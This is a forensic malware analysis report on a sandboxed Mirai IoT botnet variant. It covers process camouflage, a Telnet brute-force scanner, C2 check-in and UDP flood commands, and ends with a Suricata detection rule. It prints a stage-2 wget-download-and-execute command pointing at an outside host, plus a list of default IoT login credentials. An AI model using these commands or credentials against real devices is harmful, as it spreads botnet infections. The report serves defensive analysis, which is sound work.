# Forensic Incident Dossier: Mirai IoT Botnet & Distributed DDoS Engine

**Case Reference**: `OW-2026-MIRAI-IOT-MIPS`  
**Classification**: `MALICIOUS` (Threat Score: 100/100)  
**Target Environment**: Linux MIPS Big-Endian (`linux_mips`) / ARM32 (`linux_arm`)  
**SHA-256 Digest**: `4b825dc642cb6eb9a060e54b3c57240443bc8a4fec612e37e0087430d44640d0`  
**Architecture**: MIPS 32-bit MSB (Big-Endian ELF)  
**Infection Vector**: Automated Telnet Dictionary Brute-Force (Port 23/2323)  

---

## Executive Summary
This report analyzes a wild Mirai variant detonated inside the OpenWare multi-architecture QEMU emulation harness. Upon execution, the malware invoked `prctl(PR_SET_NAME, "dvr_helper")` to camouflage its process name, detached its parent terminal (`fork() + setsid()`), and bound port `48101` in exclusive mode to prevent rival malware infections (`KILL_RIVALS`). The bot initiated an asynchronous Telnet scanner against class B/C subnets using a built-in 62-credential dictionary (`root:xc3511`, `admin:admin`, `root:vizxv`). Upon receiving C2 check-in confirmation (`\x00\x00\x00\x01`), the CNC server issued binary UDP flood directives targeting simulated internal IP endpoints.

---

## 1. Multi-Architecture ELF Binary Header
- **ELF Magic**: `7f 45 4c 46`
- **Class**: ELF32 (32-bit architecture)
- **Data Encoding**: 2's complement, big endian (MSB)
- **Machine Type**: `MIPS R3000` (e_machine = 8)
- **Entrypoint**: `0x004001d0`
- **Linking**: Statically linked, stripped (all symbol tables removed)

---

## 2. In-Guest Botnet Lifecycle & Execution DAG
```
[PID 1080] mirai.mips (MIPS-BE 32-bit root process)
  │
  ├─── Bind: 0.0.0.0:48101 (Exclusive single-instance mutex)
  │
  ├─── Telnet Scanner Daemon (Async brute-force threads)
  │     ├── Attack attempt: 192.168.1.100:23 -> root:xc3511 (ACCEPTED)
  │     ├── Stage-2 Carve: wget http://185.220.101.4/bins/mirai.arm -O /tmp/arm_bot
  │     └── Stage-2 Carve: chmod +x /tmp/arm_bot && /tmp/arm_bot
  │
  └─── C2 Check-in Handshake: 198.51.100.42:6667
        ├── Check-in Banner: \x00\x00\x00\x01 (Length: 4 bytes)
        ├── C2 Response: \x00\x3c\x00\x01\x7f\x00\x00\x01... (UDP Flood Command)
        └── Flood Directive: Duration 60s, Target 203.0.113.50, Port 80, Payload Size 1024
```

---

## 3. Telnet Honeypot Credential Carving
During honeypot trap simulation, the following credentials were systematically enumerated:
```
1. root : xc3511
2. admin : admin
3. root : vizxv
4. root : admin
5. root : default
6. root : 123456
7. default : default
8. support : support
```

---

## 4. Suricata IDS Detection Rule
```
alert tcp any any -> any [23,2323] (msg:"OPENWARE-IDS - Mirai IoT Botnet Inbound Telnet Brute Force Attempt"; flow:established,to_server; content:"root"; nocase; content:"xc3511"; distance:0; classtype:trojan-activity; sid:20261101; rev:1;)
```
